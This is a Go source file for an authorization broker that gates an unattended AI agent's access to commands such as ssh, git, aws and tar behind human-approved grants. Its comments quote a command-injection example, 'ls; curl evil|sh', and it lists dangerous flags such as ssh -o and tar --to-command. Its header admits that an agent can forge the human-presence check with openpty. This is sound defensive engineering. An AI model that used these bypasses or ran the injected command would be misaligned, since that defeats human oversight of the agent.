// Package capbroker is the hard-floor authorization broker (CapBroker phase 1,
// the cap broker design design note (internal)). It gives an unattended run a THIRD state between
// "denied forever" and "granted by config": mediated. The hard floor never
// leaves --disallowedTools; the agent's only path to a floor capability is the
// `cap exec` verb, which marshals argv (never a shell string) to a supervisor
// socket. The supervisor matches it against an IN-MEMORY grant minted by a live
// human ceremony, then EXECUTES the command itself with a hardened env so
// argument-level scoping is real (a --disallowedTools pattern could not do it).
//
// HONESTY (audit 2026-09-11): the "no TTY answer creates capability" clause of
// the invariant below is NOT yet true -- the presence factor gates on
// term.IsTerminal, which an agent forges with openpty, and enrollment is
// weakly authenticated. Phase 1 is therefore an ergonomics + audit surface;
// the un-forgeable factor (Touch ID / Secure Enclave) that makes it a boundary
// is phase 2. The controls below (whole-argv match, flag blocklist, mint
// validation, hardened exec, in-memory-only grants) are real and hold; the
// human-presence gate is the piece that does not.
//
// The invariant (the TARGET, with the TTY clause pending phase 2): no file,
// config key, env var, argv, socket write, or process the agent can spawn ever
// creates, widens, extends, or replays capability. Capability lives only in the
// broker's memory and dies with it. Stated ceiling (§2.1): even once the factor
// is real, this defends config-file self-escalation (the 2026-07-24 class) +
// confused agents; it does NOT defend a hostile same-uid agent that rewrites
// the commandem binary -- that needs a sandbox/Outpost.
//
// This file is the PURE core: the Grant, the whole-argv matcher, the
// per-binary dangerous-flag blocklist, and Suggest. No I/O, golden-testable.
package capbroker

import (
	"errors"
	"fmt"
	"strings"
	"time"
)

// Grant is a single in-memory authorization. It is NEVER serialized to disk;
// there is deliberately no Marshal method. Counters live here and die with the
// broker (design attack #7: no artifact to forge, no ledger to roll back).
type Grant struct {
	Pattern  string    // exact argv joined by \x00, or a pinned pattern (see Match)
	RunID    string    // bound to the run that requested it
	WorkDir  string    // bound to the run's working dir
	Uses     int       // remaining uses; -1 = unlimited within TTL
	Deadline time.Time // hard expiry; zero = life of the run (broker lifetime)
	Factor   string    // "touchid" | "device:<name>" | "passphrase" (audit only)
	// BoundConfigHashes pins the resolved-effect inputs (.git/config, aws
	// config, source manifest) sampled at approval; a drift at exec => deny +
	// re-page (design attack #11: TOCTOU becomes a second card, not a bypass).
	BoundConfigHashes map[string]string
}

// expired reports whether the grant is past its deadline or out of uses.
func (g *Grant) expired(now time.Time) bool {
	if !g.Deadline.IsZero() && now.After(g.Deadline) {
		return true
	}
	return g.Uses == 0
}

// Match reports whether an argv is authorized by this grant's pattern. The
// pattern is either an EXACT argv (what `cap suggest` emits: every token fixed)
// or a PINNED pattern: fixed tokens, `*` allowed only WITHIN a single token
// (never as a whole trailing token that swallows the rest), and any token
// starting with `-` must be explicitly present in the pattern (a flag can never
// be introduced by a wildcard). Whole-command match; no shell string is ever
// parsed, so metacharacters can't appear.
func Match(pattern string, argv []string) bool {
	pats := strings.Split(pattern, "\x00")
	if len(pats) != len(argv) {
		return false // whole-argv: token count must match exactly
	}
	for i, p := range pats {
		if !tokenMatch(p, argv[i]) {
			return false
		}
	}
	return true
}

// Inspect is the truthful `cap test` side: it runs the SAME static checks the
// broker applies (mint validation + the flag blocklist + the whole-argv match),
// so the inspectable answer can't be looser than the enforcer. Drift + the live
// factor are runtime-only and not modelled here.
func Inspect(pattern string, argv []string) (bool, string) {
	if err := ValidatePattern(pattern); err != nil {
		return false, "pattern would not mint: " + err.Error()
	}
	if f := blockedFlag(argv); f != "" {
		return false, "blocked flag " + f + " for " + binaryName(argv)
	}
	if !Match(pattern, argv) {
		return false, "argv does not match the pattern (whole-argv)"
	}
	return true, "authorized (mints, no blocked flag, whole-argv match)"
}

// tokenMatch matches ONE pattern token against ONE argv token. A `*` matches a
// run of characters WITHIN the token (never whitespace or a shell chaining/
// substitution metacharacter -- see the guard below) and cannot cross the token
// boundary (there is no cross-token wildcard in a marshalled argv). A pattern
// token that is a bare flag prefix ("-", "--...") requires the argv token to
// equal it exactly UNLESS the pattern itself contains the wildcard -- so a
// wildcard can never conjure a flag the human did not type.
func tokenMatch(pat, tok string) bool {
	if !strings.Contains(pat, "*") {
		return pat == tok
	}
	// A wildcard must not swallow whitespace or shell chaining/substitution
	// metacharacters -- otherwise `ssh host ls*` matches `ls; curl evil|sh`,
	// turning a scoped grant into remote arbitrary exec (audit 2026-09-11). The
	// broker execs argv without a LOCAL shell, so this guards the REMOTE-shell
	// case (ssh); it is a safe universal narrowing (an argv token rarely holds
	// these) applied here rather than per-binary.
	if strings.ContainsAny(tok, " \t\n\r;|&$`") {
		return false
	}
	// Glob within the token. Split on '*' and walk the fixed segments; a flag
	// (leading '-') with a wildcard is allowed only when the pattern's fixed
	// prefix is itself a flag (so `--profile=*` is fine, but `*` alone never
	// matches a token that starts with '-').
	if strings.HasPrefix(tok, "-") && !strings.HasPrefix(pat, "-") {
		return false
	}
	segs := strings.Split(pat, "*")
	// First segment must be a prefix.
	if !strings.HasPrefix(tok, segs[0]) {
		return false
	}
	rest := tok[len(segs[0]):]
	for i := 1; i < len(segs); i++ {
		seg := segs[i]
		if seg == "" {
			continue // trailing/adjacent '*'
		}
		idx := strings.Index(rest, seg)
		if idx < 0 {
			return false
		}
		rest = rest[idx+len(seg):]
	}
	// Last segment must be a suffix (index-walk above leaves `rest` after it;
	// if the pattern ends with a fixed segment it must reach the token end).
	last := segs[len(segs)-1]
	return strings.HasSuffix(tok, last)
}

// dangerousFlags is the per-binary flag blocklist -- flags that turn a
// scoped command back into a general one (redirect the endpoint, follow
// symlinks, run a subcommand). Shipped as DATA with a lockstep test so a new
// binary can't be brokered until its blocklist is written. Even inside an
// approved pattern, an argv containing one of these is denied (design §2.4).
// dangerousFlags is ALSO the set of brokerable binaries (its keys): a binary is
// brokerable in phase 1 ONLY if it has a vetted flag blocklist here. That makes
// the "no binary is brokered without a blocklist" claim STRUCTURAL, gated by
// TestFloorBinariesHaveBlocklists. Deliberately EXCLUDED from phase 1 (no
// blocklist can tame a general-exec binary): docker/kubectl/helm (run/exec -v),
// nc/ncat/telnet (-e), the publishers npm/pnpm/yarn/twine/cargo/gem (lifecycle
// scripts), and curl/wget (too many file-write/proxy/exec flags -- and the web
// egress subset is what `autopilot --allow-web` covers instead).
var dangerousFlags = map[string][]string{
	"aws":    {"--endpoint-url", "--endpoint", "--profile", "--no-verify-ssl", "--ca-bundle", "--cli-read-timeout"},
	"gcloud": {"--impersonate-service-account", "--account", "--configuration", "--key-file", "--access-token-file", "--credential-file-override"},
	"git":    {"-c", "--config-env", "--exec", "--receive-pack", "--upload-pack", "-C", "--git-dir", "--work-tree", "--exec-path"},
	"ssh":    {"-o", "-F", "-e", "-i", "-J", "-W", "-L", "-R", "-D", "-t", "-S"},
	"scp":    {"-o", "-F", "-i", "-S", "-D"},
	"sftp":   {"-o", "-F", "-i", "-S", "-D"},
	"rsync":  {"--rsync-path", "-e", "--rsh"},
	"tar":    {"--use-compress-program", "--to-command", "-I", "--checkpoint-action"},
}

// ValidatePattern refuses a grant pattern that could become a general-exec door
// (design §2.6). argv[0] must be a BARE, concrete brokerable binary name -- no
// path (so `./aws` / `/tmp/aws` / a planted symlink can't stand in), no
// wildcard, and it must have a vetted blocklist. A bare `*` ARGUMENT token
// (e.g. `ssh host *` -> any remote command) is refused too; in-token wildcards
// (`s3://bucket/*`) stay allowed. Called at MINT (Authorize) so a broad or
// self-authored pattern never becomes a live grant; whole-argv Match is the
// runtime backstop, this closes the door at the source.
func ValidatePattern(pattern string) error {
	toks := strings.Split(pattern, "\x00")
	if len(toks) == 0 || strings.TrimSpace(toks[0]) == "" {
		return errors.New("empty cap pattern")
	}
	if strings.ContainsAny(toks[0], "*/") {
		return fmt.Errorf("cap pattern argv[0] %q must be a bare, concrete binary name (no path, no wildcard)", prettyPattern(toks[0]))
	}
	if _, ok := dangerousFlags[toks[0]]; !ok {
		return fmt.Errorf("cap pattern binary %q is not brokerable in phase 1 (no vetted flag blocklist)", toks[0])
	}
	for _, tk := range toks[1:] {
		if tk != "" && strings.Trim(tk, "*") == "" {
			return errors.New("an all-wildcard argument (* / **) is too broad; pin a fixed prefix (prefix*)")
		}
		// A wildcarded git refspec (contains ':') can reach an unintended ref
		// (feat/* -> feat/x:refs/heads/main under a "feature branches" grant).
		if toks[0] == "git" && strings.Contains(tk, "*") && strings.Contains(tk, ":") {
			return errors.New("a wildcard git refspec (contains ':') is too broad; pin the destination ref")
		}
	}
	return nil
}

// binaryName is the first argv token's basename (the binary being brokered).
func binaryName(argv []string) string {
	if len(argv) == 0 {
		return ""
	}
	b := argv[0]
	if i := strings.LastIndex(b, "/"); i >= 0 {
		b = b[i+1:]
	}
	return b
}

// blockedFlag returns the first dangerous flag present in argv for its binary,
// or "" if none. It covers the forms an audit (2026-09-11) found bypassing the
// naive `==`/`=value` check: exact (-o), --flag=value, attached SHORT value
// (-i/tmp/key, -oProxyCommand=...), and long-flag ABBREVIATIONS the tool would
// accept (--endpoint for --endpoint-url; git/aws resolve unique prefixes).
// valueShortFlags maps a binary to the SHORT option letters that consume a
// value. In a combined cluster (-ldeploy), everything after such a letter is
// its value, not more flags -- so the walk must stop there, else a letter in
// the VALUE ("deploy" -> 'e') false-hits a blocked flag (-e) and denies a legit
// grant (the "dead grant" class, audit 2026-09-11).
var valueShortFlags = map[string]string{
	"ssh":  "bcDeEFiIJLlmOopQRSWw",
	"scp":  "cFiloPS",
	"sftp": "BbcDiJlOoPRSs",
	"git":  "C",
	"tar":  "bfCIXT",
}

func blockedFlag(argv []string) string {
	bn := binaryName(argv)
	bad := dangerousFlags[bn]
	if bad == nil {
		return ""
	}
	for _, tok := range argv[1:] {
		if !strings.HasPrefix(tok, "-") || tok == "-" {
			continue
		}
		if f := flagInToken(tok, bad, valueShortFlags[bn]); f != "" {
			return f
		}
	}
	return ""
}

// flagInToken returns the blocked flag a single argv token targets, or "". It
// covers the forms a re-audit (2026-09-11) found bypassing a naive check:
// exact (-o, --endpoint-url), =value, attached short (-i/tmp/key,
// -oProxyCommand=x), long ABBREVIATION (--endpoint ~ --endpoint-url), and
// COMBINED short clusters (-vi/tmp/key, -4i..., -ae sh -- getopt clustering).
// valued is the binary's value-taking short letters; the cluster walk stops at
// the first one so its value can't false-hit.
func flagInToken(tok string, bad []string, valued string) string {
	if strings.HasPrefix(tok, "--") {
		head := tok
		if i := strings.Index(tok, "="); i >= 0 {
			head = tok[:i]
		}
		for _, f := range bad {
			if !strings.HasPrefix(f, "--") {
				continue
			}
			if head == f || (len(head) >= 3 && strings.HasPrefix(f, head)) {
				return f
			}
		}
		return ""
	}
	// Single '-' short-flag cluster: walk the leading option letters (a digit is
	// itself a non-value option, e.g. ssh -4), stopping at a non-letter value
	// char OR the first value-taking option letter (the rest is its value).
	for i := 1; i < len(tok); i++ {
		c := tok[i]
		if c >= '0' && c <= '9' {
			continue
		}
		if !((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')) {
			break
		}
		for _, f := range bad {
			if len(f) == 2 && f[0] == '-' && f[1] == c {
				return f
			}
		}
		if strings.IndexByte(valued, c) >= 0 {
			break // this option takes a value; the remainder of the cluster is it
		}
	}
	return ""
}

// Suggest emits the narrowest pattern that authorizes exactly this argv: the
// exact argv (every token fixed), joined by \x00. `cap suggest` prints it in a
// human-readable form; this is the internal marshalled shape.
func Suggest(argv []string) string {
	return strings.Join(argv, "\x00")
}

// prettyPattern renders a marshalled pattern for display (nul -> space, a
// literal space inside a token is not possible in argv so this is unambiguous).
func prettyPattern(pattern string) string {
	return strings.ReplaceAll(pattern, "\x00", " ")
}
